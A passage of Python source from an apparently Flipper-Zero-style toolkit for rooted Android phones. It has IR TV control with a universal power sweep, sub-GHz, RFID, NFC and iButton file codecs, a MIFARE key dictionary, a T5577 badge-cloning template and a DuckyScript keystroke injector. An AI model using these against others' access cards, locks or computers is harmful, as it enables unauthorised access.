    emit("android consumer_ir HAL: %s" % ("emitter present" if hal else "not available"),
         "ok" if hal else "info")
    emit("transmit path: consumer_ir HAL (root), lirc pulse fallback", "info")
    try:
        fd = os.open(_FLIP_IR_DEV, os.O_RDWR)
        try:
            import fcntl
            buf = bytearray(4)
            fcntl.ioctl(fd, _LIRC_GET_FEATURES, buf, True)
            feats = struct.unpack("I", buf)[0]
            buf = bytearray(4)
            fcntl.ioctl(fd, _LIRC_GET_SEND_MODE, buf, True)
            mode = struct.unpack("I", buf)[0]
            emit("features   0x%X  send_mode %d (2=pulse)" % (feats, mode), "ok")
            emit("tx pulse   %s" % ("yes" if feats & 0x02 else "no"), "ok" if feats & 0x02 else "err")
            emit("carrier    %s" % ("settable" if feats & 0x100 else "fixed"), "info")
            emit("rx         %s" % ("yes" if feats & 0x40 else "no (this is a TX-only LED)"), "info")
        finally:
            os.close(fd)
    except Exception as e:
        emit("cannot open ir device: %s (root required)" % e, "err")


def t_ir(cfg, emit):
    action = (cfg.get("action", "probe") or "probe").strip().lower()
    repeats = _intval(cfg, "repeats", 1, 1, 20)
    delay = _flip_float(cfg, "delay", 1.5, 0.0, 30.0)
    carrier = _intval(cfg, "carrier", 0, 0, 60000)

    if action in ("list", "presets", "brands"):
        emit("built-in TV presets (brand: buttons)", "info")
        for b, (proto, addr, keys) in sorted(_IR_BRANDS.items()):
            uniq = sorted(set(keys.keys()))
            emit("%-8s %s  address 0x%02X  %s" % (b, proto, addr, ", ".join(uniq)), "out")
        emit("universal power sweep codes: %d" % len(_IR_POWER_CODES), "info")
        emit("actions: probe/send/button/file/parse/universal", "info")
        return

    if action == "parse":
        path = _flip_path(cfg.get("file", ""), _FLIP_IR_DIR, "tv.ir")
        try:
            entries = _ir_parse_text(_flip_read(path))
        except Exception as e:
            emit("cannot read %s: %s" % (path, e), "err")
            return
        emit("file %s  entries %d" % (path, len(entries)), "ok")
        for i, e in enumerate(entries):
            emit("%3d  %-24s %-10s %s" % (i + 1, (e.get("name") or "?")[:24],
                                           e.get("type", "?"), e.get("protocol", "")), "out")
        if not entries:
            emit("no signals found - expected Flipper .ir format", "err")
        return

    if action == "probe":
        if not _need_root("ir", cfg, emit):
            return
        _ir_probe(emit)
        return

    if not _need_root("ir", cfg, emit):
        return

    if action == "send":
        proto = cfg.get("protocol", "NEC")
        addr = _flip_num(cfg.get("address", "0"))
        cmd = _flip_num(cfg.get("command", "0"))
        frame, auto_carrier = _ir_encode(proto, addr, cmd, repeats)
        if not frame:
            emit("unsupported protocol %r (NEC, NECext, Samsung32, SIRC, SIRC15, SIRC20, JVC, RC5)" % proto, "err")
            return
        use_carrier = carrier or auto_carrier or 38000
        try:
            _ir_send_raw(frame, use_carrier)
        except Exception as e:
            emit("ir transmit failed: %s" % e, "err")
            return
        emit("sent %s address 0x%X command 0x%X  %d us, %d repeat(s), %dHz"
             % (proto, addr, cmd, sum(frame), repeats, use_carrier), "ok")
        return

    if action == "button":
        found = _ir_preset(cfg.get("brand", ""), cfg.get("button", ""))
        if not found:
            emit("unknown brand/button. use action=list to see presets", "err")
            return
        proto, addr, cmd = found
        frame, auto_carrier = _ir_encode(proto, addr, cmd, repeats)
        if not frame:
            emit("encoder unavailable for %s" % proto, "err")
            return
        try:
            _ir_send_raw(frame, carrier or auto_carrier or 38000)
        except Exception as e:
            emit("ir transmit failed: %s" % e, "err")
            return
        emit("sent %s %s (%s 0x%X/0x%X)" % (cfg.get("brand"), cfg.get("button"),
                                             proto, addr, cmd), "ok")
        return

    if action == "file":
        path = _flip_path(cfg.get("file", ""), _FLIP_IR_DIR, "tv.ir")
        try:
            entries = _ir_parse_text(_flip_read(path))
        except Exception as e:
            emit("cannot read %s: %s" % (path, e), "err")
            return
        if not entries:
            emit("no signals in %s" % path, "err")
            return
        want = (cfg.get("button", "") or "").strip().lower()
        picked = []
        if want in ("", "all", "*"):
            picked = entries if want in ("all", "*") else []
        if not picked and want:
            picked = [e for e in entries if want in (e.get("name", "").lower())]
        if not picked:
            emit("file has %d signals - set button=<name> or button=all" % len(entries), "info")
            for i, e in enumerate(entries[:40]):
                emit("%3d  %s" % (i + 1, e.get("name", "?")), "out")
            if len(entries) > 40:
                emit("... %d more" % (len(entries) - 40), "info")
            return
        sent = 0
        for e in picked:
            frame, auto_carrier = _ir_entry_frame(e, repeats)
            if not frame:
                emit("skip %s: unsupported protocol %s" % (e.get("name", "?"), e.get("protocol", "?")), "err")
                continue
            try:
                _ir_send_raw(frame, carrier or auto_carrier or 38000)
                sent += 1
                emit("sent %-24s %-9s %d us" % (e.get("name", "?")[:24],
                                                e.get("protocol", e.get("type", "?")), sum(frame)), "ok")
            except Exception as ex:
                emit("send %s failed: %s" % (e.get("name", "?"), ex), "err")
            if len(picked) > 1:
                time.sleep(delay)
        emit("signals sent: %d/%d" % (sent, len(picked)), "ok" if sent else "err")
        return

    if action == "universal":
        emit("universal power sweep: %d codes, %.1fs apart" % (len(_IR_POWER_CODES), delay), "info")
        emit("point the phone at the TV and stop when it switches off", "info")
        sent = 0
        for i, (proto, addr_s, cmd_s) in enumerate(_IR_POWER_CODES):
            addr = _flip_num(addr_s)
            cmd = _flip_num(cmd_s)
            frame, auto_carrier = _ir_encode(proto, addr, cmd, 1)
            if not frame:
                continue
            try:
                _ir_send_raw(frame, carrier or auto_carrier or 38000)
                sent += 1
                emit("%3d/%d  %-9s 0x%02X/0x%02X" % (i + 1, len(_IR_POWER_CODES),
                                                     proto, addr & 0xFF, cmd & 0xFF), "out")
            except Exception as e:
                emit("transmit failed: %s" % e, "err")
                break
            time.sleep(delay)
        emit("universal sweep done: %d frames" % sent, "ok")
        return

    emit("action must be probe/send/button/file/parse/list/universal", "err")


# --------------------------------------------------------------------------------------
# sub-ghz — Flipper .sub file codec and RAW analyser (the phone has no sub-ghz radio)
# --------------------------------------------------------------------------------------
def _sub_parse(text):
    fields = {}
    raw = []
    for line in text.splitlines():
        if ":" not in line:
            continue
        k, v = line.split(":", 1)
        k = k.strip().lower()
        v = v.strip()
        if k == "raw_data":
            raw += [int(x) for x in re.findall(r"-?\d+", v)]
        elif k in ("filetype", "version", "frequency", "preset", "protocol", "bit", "key", "te"):
            fields[k] = v
        else:
            fields.setdefault(k, v)
    return fields, raw


def _sub_analyze(raw, emit):
    pulses = [abs(x) for x in raw if x]
    if not pulses:
        emit("no RAW_Data timings", "err")
        return
    marks = [x for x in raw if x > 0]
    spaces = [-x for x in raw if x < 0]
    small = sorted(x for x in pulses if x < 3000)
    te = small[len(small) // 4] if small else 0
    emit("pulses %d  marks %d  spaces %d" % (len(pulses), len(marks), len(spaces)), "info")
    emit("longest %d us  shortest %d us  estimated TE %d us" % (max(pulses), min(pulses), te), "info")
    hist = {}
    for x in pulses:
        bucket = int(round(x / 50.0)) * 50
        hist[bucket] = hist.get(bucket, 0) + 1
    emit("duration histogram (us:count)", "info")
    for k in sorted(hist, key=lambda z: -hist[z])[:8]:
        emit("  %6d : %d" % (k, hist[k]), "out")
    if te:
        emit("approx bits at TE: %d" % int(sum(pulses) / (te * 2)), "info")


def t_subghz(cfg, emit):
    action = (cfg.get("action", "parse") or "parse").strip().lower()
    if action == "status":
        emit("sub-ghz radio: none on this phone (no CC1101 / Si4463)", "err")
        emit("this module reads, writes and analyses Flipper .sub files offline", "info")
        emit("supported: key files, RAW captures, timing analysis, Princeton generation", "info")
        return

    path = _flip_path(cfg.get("file", ""), _FLIP_SUB_DIR, "")
    if not path:
        emit("file required (a .sub file)", "err")
        return

    if action in ("parse", "analyze", "info"):
        try:
            text = _flip_read(path)
        except Exception as e:
            emit("cannot read %s: %s" % (path, e), "err")
            return
        fields, raw = _sub_parse(text)
        if not fields:
            emit("not a flipper .sub file: %s" % path, "err")
            return
        emit("file %s" % path, "ok")
        for k in ("filetype", "version", "frequency", "preset", "protocol", "bit", "key", "te"):
            if k in fields:
                emit("%-10s %s" % (k, fields[k]), "out")
        if raw:
            emit("raw_data   %d timings" % len(raw), "out")
            _sub_analyze(raw, emit)
        else:
            key_s = fields.get("key", "")
            kb = _flip_hexbytes(key_s)
            try:
                bits = int(fields.get("bit", "0"))
            except Exception:
                bits = 0
            if kb and bits:
                value = int.from_bytes(kb, "big") & ((1 << bits) - 1)
                emit("key int    0x%0*X  (%d bit)" % (max(1, bits // 4), value, bits), "ok")
                emit("key bin    %s" % format(value, "0%db" % bits), "out")
        return

    if action == "gen":
        proto = (cfg.get("protocol", "Princeton") or "Princeton").strip()
        bits = _intval(cfg, "bit", 24, 1, 64)
        key = _flip_num(cfg.get("key", "0"))
        te = _intval(cfg, "te", 403, 50, 2000)
        freq = _intval(cfg, "frequency", 433920000, 300000000, 928000000)
        preset = (cfg.get("preset", "FuriHalSubGhzPresetOok650Async") or
                  "FuriHalSubGhzPresetOok650Async").strip()
        out = _flip_path(cfg.get("output", ""), _FLIP_SUB_DIR, "generated.sub")
        key_bytes = key.to_bytes(8, "big")
        body = ("Filetype: Flipper SubGhz Key File\n"
                "Version: 1\n"
                "Frequency: %d\n"
                "Preset: %s\n"
                "Protocol: %s\n"
                "Bit: %d\n"
                "Key: %s\n"
                "TE: %d\n" % (freq, preset, proto, bits, _flip_hx(key_bytes), te))
        try:
            _flip_write(out, body)
        except Exception as e:
            emit("cannot write %s: %s" % (out, e), "err")
            return
        emit("wrote %s" % out, "ok")
        emit("%s  %d bit  0x%X  TE %d us  %s" % (proto, bits, key, te, preset), "ok")
        return

    emit("action must be parse/analyze/gen/status", "err")


# --------------------------------------------------------------------------------------
# 125 khz rfid — EM4100 / T5577 / HID prox codecs (no reader hardware on the phone)
# --------------------------------------------------------------------------------------
def _em4100_info(data):
    value = int.from_bytes(data, "big")
    return value


def t_rfid(cfg, emit):
    action = (cfg.get("action", "parse") or "parse").strip().lower()

    if action == "status":
        emit("125 khz rfid: no antenna / reader on this phone", "err")
        emit("this module decodes and builds Flipper .rfid files offline", "info")
        emit("supported: EM4100, T5577 block template, HID prox hex", "info")
        return

    if action == "decode":
        data = _flip_hexbytes(cfg.get("data", ""))
        if len(data) < 5:
            emit("need 5 hex bytes (EM4100 id), e.g. data=01 02 03 04 05", "err")
            return
        data = data[:5]
        value = _em4100_info(data)
        emit("EM4100 id   %s" % _flip_hx(data), "ok")
        emit("decimal     %d" % value, "out")
        emit("40 bit      %s" % format(value, "040b"), "out")
        emit("facility    %d  card %d  (common split)" % ((value >> 32) & 0xFF, value & 0xFFFFFFFF), "info")
        return

    if action == "t5577":
        data = _flip_hexbytes(cfg.get("data", ""))
        if len(data) < 5:
            emit("need 5 hex bytes (EM4100 id) for the T5577 template", "err")
            return
        data = data[:5]
        w1 = int.from_bytes(data[:4], "big")
        w2 = int.from_bytes(b"\x00" + data[4:], "big")
        emit("T5577 EM4100 template (verify against your writer)", "info")
        emit("config  0x00148040", "out")
        emit("block1  0x%08X" % w1, "out")
        emit("block2  0x%08X" % w2, "out")
        emit("id      %s" % _flip_hx(data), "out")
        return

    if action == "gen":
        data_s = cfg.get("data", "")
        data = _flip_hexbytes(data_s)
        if len(data) < 5:
            emit("need 5 hex bytes, e.g. data=01 02 03 04 05", "err")
            return
        out = _flip_path(cfg.get("output", ""), _FLIP_DIR, "generated.rfid")
        body = ("Filetype: Flipper RFID key\nVersion: 1\nKey type: EM4100\nData: %s\n"
                % _flip_hx(data[:5]))
        try:
            _flip_write(out, body)
        except Exception as e:
            emit("cannot write %s: %s" % (out, e), "err")
            return
        emit("wrote %s  EM4100 %s" % (out, _flip_hx(data[:5])), "ok")
        return

    if action in ("parse", "info"):
        path = _flip_path(cfg.get("file", ""), _FLIP_DIR, "")
        if not path:
            emit("file required (a .rfid file)", "err")
            return
        try:
            text = _flip_read(path)
        except Exception as e:
            emit("cannot read %s: %s" % (path, e), "err")
            return
        fields = {}
        for line in text.splitlines():
            if ":" in line:
                k, v = line.split(":", 1)
                fields[k.strip().lower()] = v.strip()
        emit("file %s" % path, "ok")
        for k in ("filetype", "version", "key type", "data"):
            if k in fields:
                emit("%-10s %s" % (k, fields[k]), "out")
        data = _flip_hexbytes(fields.get("data", ""))
        if len(data) >= 5:
            value = _em4100_info(data[:5])
            emit("em4100     0x%010X  decimal %d" % (value, value), "ok")
        return

    emit("action must be parse/decode/t5577/gen/status", "err")


# --------------------------------------------------------------------------------------
# nfc — .nfc files, NDEF records and a mifare key dictionary (no live nfc service)
# --------------------------------------------------------------------------------------
_MIFARE_KEYS = [
    "FFFFFFFFFFFF", "000000000000", "A0A1A2A3A4A5", "D3F7D3F7D3F7",
    "AABBCCDDEEFF", "1A2B3C4D5E6F", "123456789ABC", "B0B1B2B3B4B5",
    "4D3A99C351DD", "1A982C7E459A", "A64598A77478", "26940B21FF5D",
    "FC00018778F7", "5C598C9C58B5", "E4D2770A89BE", "5A7A6B7C8D9E",
    "3B7E4A8C1D2F", "7F3B4C5D6E7F", "0123456789AB", "F0E1D2C3B4A5",
]


def _nfc_parse(text):
    fields = {}
    pages = []
    blocks = []
    for line in text.splitlines():
        if ":" not in line:
            continue
        k, v = line.split(":", 1)
        k = k.strip()
        v = v.strip()
        kl = k.lower()
        m = re.match(r"(page|block)\s+(\d+)", kl)
        if m:
            payload = _flip_hexbytes(v)
            (pages if m.group(1) == "page" else blocks).append((int(m.group(2)), payload))
        else:
            fields[kl] = v
    return fields, pages, blocks


def _ndef_text(text, lang="en"):
    payload = b"\x02" + lang.encode("ascii", "ignore") + text.encode("utf-8")
    record = b"\xd1\x01" + bytes([len(payload) & 0xFF]) + b"T" + payload
    return b"\x03" + bytes([len(record) & 0xFF]) + record + b"\xfe"


def _ndef_uri(uri):
    prefixes = [("http://www.", 0x01), ("https://www.", 0x02),
                ("http://", 0x03), ("https://", 0x04),
                ("tel:", 0x05), ("mailto:", 0x06)]
    code = 0
    for p, c in prefixes:
        if uri.startswith(p):
            code = c
            uri = uri[len(p):]
            break
    payload = bytes([code]) + uri.encode("utf-8")
    record = b"\xd1\x01" + bytes([len(payload) & 0xFF]) + b"U" + payload
    return b"\x03" + bytes([len(record) & 0xFF]) + record + b"\xfe"


def t_nfc(cfg, emit):
    action = (cfg.get("action", "status") or "status").strip().lower()

    if action in ("status", "probe"):
        rc, out, _ = _run_sh("pm list features", timeout=10)
        has = "android.hardware.nfc" in (out or "")
        emit("nfc feature: %s" % ("present" if has else "not exposed"), "ok" if has else "err")
        rc, out, _ = _run_sh("dumpsys nfc", root=True, timeout=10)
        emit("nfc service: %s" % ("reachable" if out.strip() else "not reachable"), "ok" if out.strip() else "info")
        rc, out, _ = _run_sh("ls /dev/nfc* /dev/pn5* 2>/dev/null", root=True, timeout=8)
        emit("nfc device nodes: %s" % (out.strip() or "none"), "info")
        emit("android does not expose raw nfc frames to a shell/python process", "info")
        emit("this module works on Flipper .nfc files and NDEF payloads offline", "info")
        return

    if action == "keys":
        emit("mifare classic dictionary (%d keys)" % len(_MIFARE_KEYS), "info")
        for k in _MIFARE_KEYS:
            emit(k, "out")
        return

    if action == "ndef":
        text = cfg.get("text", "")
        uri = cfg.get("uri", "")
        if uri:
            msg = _ndef_uri(uri)
            emit("NDEF uri   %s" % uri, "ok")
        elif text:
            msg = _ndef_text(text)
            emit("NDEF text  %s" % text, "ok")
        else:
            emit("set text=... or uri=...", "err")
            return
        emit("length     %d bytes" % len(msg), "info")
        emit(_flip_hx(msg), "out")
        return

    if action == "gen":
        uid = _flip_hexbytes(cfg.get("uid", "01 02 03 04"))
        if len(uid) < 4:
            emit("uid needs 4 hex bytes", "err")
            return
        uid = uid[:4]
        out = _flip_path(cfg.get("output", ""), _FLIP_NFC_DIR, "generated.nfc")
        body = ["Filetype: Flipper NFC device", "Version: 4",
                "Device type: Mifare Classic", "Data format version: 2",
                "UID: %s" % _flip_hx(uid), "ATQA: 00 04", "SAK: 08"]
        for sector in range(16):
            for block in range(4):
                body.append("Block %d: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00"
                            % (sector * 4 + block))
        try:
            _flip_write(out, "\n".join(body) + "\n")
        except Exception as e:
            emit("cannot write %s: %s" % (out, e), "err")
            return
        emit("wrote %s  mifare classic 1k  uid %s" % (out, _flip_hx(uid)), "ok")
        return

    if action in ("parse", "info"):
        path = _flip_path(cfg.get("file", ""), _FLIP_NFC_DIR, "")
        if not path:
            emit("file required (a .nfc file)", "err")
            return
        try:
            text = _flip_read(path)
        except Exception as e:
            emit("cannot read %s: %s" % (path, e), "err")
            return
        fields, pages, blocks = _nfc_parse(text)
        emit("file %s" % path, "ok")
        for k in ("filetype", "version", "device type", "data format version",
                  "uid", "atqa", "sak", "mifare version"):
            if k in fields:
                emit("%-18s %s" % (k, fields[k]), "out")
        if pages:
            emit("pages      %d" % len(pages), "info")
            for n, data in pages[:8]:
                emit("  page %-3d %s" % (n, _flip_hx(data)), "out")
        if blocks:
            emit("blocks     %d" % len(blocks), "info")
            for n, data in blocks[:8]:
                emit("  block %-3d %s" % (n, _flip_hx(data)), "out")
        return

    emit("action must be status/keys/ndef/parse/gen", "err")


# --------------------------------------------------------------------------------------
# ibutton — Dallas / Cyfral / Metakom codecs (no 1-wire port on the phone)
# --------------------------------------------------------------------------------------
def _dallas_crc(data):
    crc = 0
    for b in data:
        for _ in range(8):
            mix = (crc ^ b) & 1
            crc >>= 1
            if mix:
                crc ^= 0x8C
            b >>= 1
    return crc & 0xFF


def t_ibutton(cfg, emit):
    action = (cfg.get("action", "parse") or "parse").strip().lower()
    if action == "status":
        emit("1-wire / ibutton: no exposed 1-wire port on this phone", "err")
        emit("this module validates and builds Flipper .ibtn files offline", "info")
        return

    if action == "crc":
        data = _flip_hexbytes(cfg.get("data", ""))
        if len(data) < 7:
            emit("need 7 hex bytes (dallas serial)", "err")
            return
        crc = _dallas_crc(data[:7])
        emit("serial %s" % _flip_hx(data[:7]), "out")
        emit("crc    0x%02X  full %s" % (crc, _flip_hx(data[:7] + bytes([crc]))), "ok")
        return

    if action == "gen":
        data = _flip_hexbytes(cfg.get("data", ""))
        if len(data) < 7:
            emit("need 7 hex bytes for a dallas key", "err")
            return
        full = data[:7] + bytes([_dallas_crc(data[:7])])
        out = _flip_path(cfg.get("output", ""), _FLIP_DIR, "generated.ibtn")
        body = ("Filetype: Flipper iButton key\nVersion: 1\nKey type: Dallas\nData: %s\n"
                % _flip_hx(full))
        try:
            _flip_write(out, body)
        except Exception as e:
            emit("cannot write %s: %s" % (out, e), "err")
            return
        emit("wrote %s  dallas %s" % (out, _flip_hx(full)), "ok")
        return

    if action in ("parse", "info"):
        path = _flip_path(cfg.get("file", ""), _FLIP_DIR, "")
        if not path:
            emit("file required (a .ibtn file)", "err")
            return
        try:
            text = _flip_read(path)
        except Exception as e:
            emit("cannot read %s: %s" % (path, e), "err")
            return
        fields = {}
        for line in text.splitlines():
            if ":" in line:
                k, v = line.split(":", 1)
                fields[k.strip().lower()] = v.strip()
        emit("file %s" % path, "ok")
        for k in ("filetype", "version", "key type", "data"):
            if k in fields:
                emit("%-10s %s" % (k, fields[k]), "out")
        data = _flip_hexbytes(fields.get("data", ""))
        if len(data) >= 8 and fields.get("key type", "").lower() == "dallas":
            ok = data[7] == _dallas_crc(data[:7])
            emit("dallas crc  %s (0x%02X)" % ("ok" if ok else "BAD", data[7]), "ok" if ok else "err")
        return

    emit("action must be parse/crc/gen/status", "err")


# --------------------------------------------------------------------------------------
# badusb — DuckyScript compiler + HID report stream (uses an existing /dev/hidg* only)
# --------------------------------------------------------------------------------------
_HID_MODS = {
    "CTRL": 0x01, "CONTROL": 0x01, "LEFTCTRL": 0x01, "LEFT_CONTROL": 0x01,
    "SHIFT": 0x02, "LEFTSHIFT": 0x02, "LEFT_SHIFT": 0x02,
    "ALT": 0x04, "LEFTALT": 0x04, "LEFT_ALT": 0x04,
    "GUI": 0x08, "WINDOWS": 0x08, "WIN": 0x08, "COMMAND": 0x08, "LEFTGUI": 0x08,
    "RCTRL": 0x10, "RIGHTCTRL": 0x10, "RSHIFT": 0x20, "RIGHTSHIFT": 0x20,
    "RALT": 0x40, "RIGHTALT": 0x40, "RGUI": 0x80, "RIGHTGUI": 0x80,
}
_HID_NAMES = {
    "ENTER": 0x28, "RETURN": 0x28, "TAB": 0x2B, "ESC": 0x29, "ESCAPE": 0x29,
    "SPACE": 0x2C, "BACKSPACE": 0x2A, "DELETE": 0x4C, "DEL": 0x4C, "INSERT": 0x49,
    "HOME": 0x4A, "END": 0x4D, "PAGEUP": 0x4B, "PAGEDOWN": 0x4E,
    "UP": 0x52, "DOWN": 0x51, "LEFT": 0x50, "RIGHT": 0x4F,
    "CAPSLOCK": 0x39, "NUMLOCK": 0x53, "SCROLLLOCK": 0x47,
    "PRINTSCREEN": 0x46, "PAUSE": 0x48, "BREAK": 0x48,
    "MENU": 0x65, "APP": 0x65, "CONTEXT": 0x65,
    "F1": 0x3A, "F2": 0x3B, "F3": 0x3C, "F4": 0x3D, "F5": 0x3E, "F6": 0x3F,
    "F7": 0x40, "F8": 0x41, "F9": 0x42, "F10": 0x43, "F11": 0x44, "F12": 0x45,
}


def _hid_char(ch):
    if "a" <= ch <= "z":
        return 0x04 + ord(ch) - ord("a"), 0
    if "A" <= ch <= "Z":
        return 0x04 + ord(ch) - ord("A"), 1
    if "1" <= ch <= "9":
        return 0x1E + ord(ch) - ord("1"), 0
    table = {
        "0": (0x27, 0), " ": (0x2C, 0), "\n": (0x28, 0), "\t": (0x2B, 0),
        "-": (0x2D, 0), "=": (0x2E, 0), "[": (0x2F, 0), "]": (0x30, 0),
        "\\": (0x31, 0), ";": (0x33, 0), "'": (0x34, 0), "`": (0x35, 0),
        ",": (0x36, 0), ".": (0x37, 0), "/": (0x38, 0),
        "!": (0x1E, 1), "@": (0x1F, 1), "#": (0x20, 1), "$": (0x21, 1),
        "%": (0x22, 1), "^": (0x23, 1), "&": (0x24, 1), "*": (0x25, 1),
        "(": (0x26, 1), ")": (0x27, 1), "_": (0x2D, 1), "+": (0x2E, 1),
        "{": (0x2F, 1), "}": (0x30, 1), "|": (0x31, 1), ":": (0x33, 1),
        '"': (0x34, 1), "~": (0x35, 1), "<": (0x36, 1), ">": (0x37, 1),
        "?": (0x38, 1),
    }
    return table.get(ch)


def _hid_report(mod, key):
    return bytes([mod & 0xFF, 0, key & 0xFF, 0, 0, 0, 0, 0])


def _ducky_compile(source, default_delay=0):
    events = []
    delay = max(0, int(default_delay))

    def tap(mod, key):
        events.append(("report", _hid_report(mod, key)))
        events.append(("report", b"\x00" * 8))

    def text(s):
        for ch in s:
            got = _hid_char(ch)
            if got:
                key, shift = got
                tap(0x02 if shift else 0, key)
            if delay:
                events.append(("delay", delay))

    for raw in source.splitlines():
        line = raw.strip()
        if not line or line.upper().startswith("REM"):
            continue
        parts = line.split(None, 1)
        cmd = parts[0].upper()
        rest = parts[1] if len(parts) > 1 else ""
        if cmd in ("DELAY",):
            try:
                events.append(("delay", max(0, int(rest.strip()))))
            except Exception:
                pass
            continue
        if cmd in ("DEFAULT_DELAY", "DEFAULTDELAY"):
            try:
                delay = max(0, int(rest.strip()))
            except Exception:
                pass
            continue
        if cmd == "STRING":
            text(rest)
            continue
        if cmd == "STRINGLN":
            text(rest)
            tap(0, 0x28)
            continue
        toks = line.split()
        mod = 0
        key = None
        for tok in toks:
            up = tok.upper()
            if up in _HID_MODS:
                mod |= _HID_MODS[up]
                continue
            if up in _HID_NAMES:
                key = _HID_NAMES[up]
                continue
            got = _hid_char(tok)
            if got:
                key, shift = got
                if shift:
                    mod |= 0x02
                continue
        if key is not None:
            tap(mod, key)
            if delay:
                events.append(("delay", delay))
    return events


_DUCKY_PRESETS = {
    "hello": "STRINGLN Hello from cyberkit\n",
    "notepad": "GUI r\nDELAY 600\nSTRING notepad\nENTER\nDELAY 800\nSTRINGLN cyberkit badusb test\n",
    "lock": "GUI l\n",
    "terminal": "CTRL ALT t\nDELAY 700\nSTRINGLN echo cyberkit\n",
    "typetest": "STRING The quick brown fox 0123456789 !@#$%^&*()\nENTER\n",
}


def _badusb_check(emit):
    emit("usb gadget check", "info")
    for p in ("/config/usb_gadget/g1", "/config/usb_gadget/g1/functions"):
        emit("%-36s %s" % (p, "present" if os.path.exists(p) else "missing"), "ok" if os.path.exists(p) else "info")
    rc, out, _ = _run_sh("ls /config/usb_gadget/g1/functions 2>/dev/null | grep '^hid\\.'", root=True, timeout=8)
    emit("hid function: %s" % (out.strip() or "not enabled"), "ok" if out.strip() else "info")
    rc, out, _ = _run_sh("ls /dev/hidg* 2>/dev/null", root=True, timeout=8)
    emit("hid device:   %s" % (out.strip() or "none"), "ok" if out.strip() else "err")
    rc, out, _ = _run_sh("getprop sys.usb.config", timeout=8)
    emit("usb config:   %s" % (out.strip() or "?"), "info")
    emit("run needs an existing /dev/hidg0 (HID gadget already linked by the kernel/rom)", "info")
    emit("this module does not reconfigure usb because that drops adb/file transfer", "info")


def t_badusb(cfg, emit):
    action = (cfg.get("action", "compile") or "compile").strip().lower()
    if action == "check":
        _badusb_check(emit)
        return
    if action == "payloads":
        for name, script in sorted(_DUCKY_PRESETS.items()):
            emit("%-10s %s" % (name, script.replace("\n", " | ")[:100]), "out")
        return
    if action == "compile":
        preset = (cfg.get("preset", "") or "").strip().lower()
        script = cfg.get("script", "") or ""
        path = (cfg.get("file", "") or "").strip()
        if path:
            try:
                script = _flip_read(os.path.expanduser(path))
            except Exception as e:
                emit("cannot read %s: %s" % (path, e), "err")
                return
        elif not script and preset in _DUCKY_PRESETS:
            script = _DUCKY_PRESETS[preset]
        elif not script and not preset:
            script = _DUCKY_PRESETS["hello"]
        if not script.strip():
            emit("empty script (use preset=hello or script='STRINGLN hi')", "err")
            return
        script = script.replace("\\n", "\n")
        events = _ducky_compile(script, _intval(cfg, "default_delay", 0, 0, 5000))
        if not events:
            emit("nothing compiled", "err")
            return
        lines = ["# cyberkit badusb report stream", "# DELAY <ms> | REPORT <8 hex bytes>"]
        for kind, val in events:
            if kind == "delay":
                lines.append("DELAY %d" % val)
            else:
                lines.append("REPORT " + _flip_hx(val))
        out = (cfg.get("output", "") or "").strip()
        if out:
            out = os.path.expanduser(out)
            try:
                _flip_write(out, "\n".join(lines) + "\n")
                emit("wrote %s  %d events" % (out, len(events)), "ok")
            except Exception as e:
                emit("cannot write %s: %s" % (out, e), "err")
                return
        else:
            emit("compiled %d events (%d reports)" % (len(events),
                 sum(1 for k, _ in events if k == "report")), "ok")
            for line in lines[:24]:
                emit(line, "out")
            if len(lines) > 24:
                emit("... %d more lines (set output=path to save)" % (len(lines) - 24), "info")
        return
    if action == "run":
        if (cfg.get("confirm", "") or "").strip().upper() not in ("YES", "Y", "CONFIRM"):
            emit("refusing to type into a live host without confirm=YES", "err")
            emit("connect the phone to the target, ensure /dev/hidg0 exists, then retry", "info")
            return
        rc, out, _ = _run_sh("ls /dev/hidg* 2>/dev/null", root=True, timeout=8)
        nodes = (out or "").split()
        if not nodes:
            emit("no /dev/hidg* - this rom has not linked a HID gadget", "err")
            emit("action=check explains the current usb state", "info")
            return
        preset = (cfg.get("preset", "") or "").strip().lower()
        script = cfg.get("script", "") or ""
        path = (cfg.get("file", "") or "").strip()
        if path:
            script = _flip_read(os.path.expanduser(path))
        elif not script and preset in _DUCKY_PRESETS:
            script = _DUCKY_PRESETS[preset]
        if not script.strip():
            emit("empty script", "err")
            return
        script = script.replace("\\n", "\n")
        events = _ducky_compile(script, _intval(cfg, "default_delay", 0, 0, 5000))
        node = nodes[0]
        try:
            fd = os.open(node, os.O_WRONLY)
        except Exception as e:
            emit("cannot open %s: %s" % (node, e), "err")
            return
        try:
            for kind, val in events:
                if kind == "delay":
                    if val:
                        time.sleep(val / 1000.0)
                else:
                    os.write(fd, val)
                    time.sleep(0.01)
        finally:
            os.close(fd)
        emit("typed %d events into %s" % (len(events), node), "ok")
        return
    emit("action must be compile/check/payloads/run", "err")


# --------------------------------------------------------------------------------------
# gpio — flipper pinout reference and phone port probe (android exposes no gpio)
# --------------------------------------------------------------------------------------
_FLIPPER_PINS = [
    (1, "5V", "power out"), (2, "PA7", "gpio/adc/pwm"), (3, "PA6", "gpio/adc"),
    (4, "PA4", "gpio/adc/pwm"), (5, "PB3", "gpio"), (6, "PB2", "gpio"),
    (7, "PC3", "gpio/adc"), (8, "GND", "ground"), (9, "3V3", "power out"),
    (10, "PA14", "swd clk"), (11, "GND", "ground"), (12, "PA13", "swd io"),
    (13, "PB6", "usart tx"), (14, "PB7", "usart rx"), (15, "PC1", "gpio/adc"),
    (16, "PC0", "gpio/adc"), (17, "PB14", "ibutton"), (18, "GND", "ground"),
]


def t_gpio(cfg, emit):
    action = (cfg.get("action", "pins") or "pins").strip().lower()
    if action in ("pins", "map", "list"):
        emit("flipper zero gpio header (top row 1-9, bottom 10-18)", "info")
        for n, name, use in _FLIPPER_PINS:
            emit("%2d  %-5s %s" % (n, name, use), "out")
        emit("danger pins PB8 (speaker) and PB9 (ir tx) are internal", "info")
        return
    if action == "probe":
        emit("android gpio probe", "info")
        for p in ("/sys/class/gpio", "/dev/gpiochip0", "/dev/gpiochip1"):
            emit("%-22s %s" % (p, "present" if os.path.exists(p) else "missing"), "info")
        rc, out, _ = _run_sh("ls /sys/class/gpio 2>/dev/null", root=True, timeout=8)
        emit("exported lines: %s" % (out.strip() or "none"), "info")
        emit("no gpio header is exposed on a stock phone", "info")
        return
    if action == "uart":
        emit("serial devices", "info")
        try:
            names = sorted(n for n in os.listdir("/dev") if n.startswith(("ttyACM", "ttyUSB", "ttyHS", "ttyS")))
        except Exception:
            names = []
        for n in names[:40]:
            emit("/dev/" + n, "out")
        if not names:
            emit("none visible", "info")
        return
    emit("action must be pins/probe/uart", "err")


# --------------------------------------------------------------------------------------
# flipper — suite status matrix
